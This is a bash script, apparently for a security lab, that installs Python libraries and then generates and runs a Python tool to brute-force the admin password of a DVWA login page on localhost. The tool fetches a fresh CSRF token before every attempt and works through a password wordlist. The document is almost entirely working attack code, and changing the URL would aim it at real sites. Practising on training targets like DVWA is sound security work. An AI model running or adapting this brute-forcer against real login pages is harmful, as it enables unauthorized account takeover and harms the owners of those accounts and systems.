#!/bin/bash


TARGET_URL="http://localhost/DVWA/vulnerabilities/brute/?username=admin&password=password&Login=Login#"
USERNAME="admin"                    # The username to brute force
PASSWORD_FILE="passwords.txt"       # File containing a list of passwords to test


echo "Checking for Python dependencies..."
python3 -c "import requests, bs4" 2>/dev/null || {
    echo "Required Python libraries 'requests' and 'bs4' are not installed."
    echo "Installing them now..."
    pip3 install requests beautifulsoup4 || {
        echo "Failed to install Python dependencies. Exiting..."
        exit 1
    }
}


cat << 'EOF' > dvwa_bruteforce.py
import requests
from bs4 import BeautifulSoup

# Variables
login_url = "http://localhost/DVWA/login.php"
username = "admin"  # Update if needed
password_file = "passwords.txt"

# Start a session to maintain cookies
session = requests.Session()

# Read passwords from file
with open(password_file, "r") as file:
    passwords = file.read().splitlines()

for password in passwords:
    # Fetch the login page to extract the CSRF token
    response = session.get(login_url)
    soup = BeautifulSoup(response.text, "html.parser")

    # Extract the CSRF token
    csrf_token = soup.find("input", {"name": "user_token"})
    if csrf_token is None:
        print("CSRF token not found. Ensure the target URL is correct and the security level is set to Low/Medium.")
        break
    csrf_token = csrf_token["value"]

    # Prepare login data
    login_data = {
        "username": username,
        "password": password,
        "Login": "Login",
        "user_token": csrf_token,
    }

    # Send the login request
    result = session.post(login_url, data=login_data)

    # Check the response for success or failure
    if "Login failed" not in result.text:
        print(f"Success! Username: {username}, Password: {password}")
        break
    else:
        print(f"Failed attempt with password: {password}")
EOF

# Run the Python script
echo "Starting brute force attack on DVWA login page..."
python3 dvwa_bruteforce.py

# Clean up (optional)
# Uncomment the line below to remove the Python script after execution
# rm dvwa_bruteforce.py
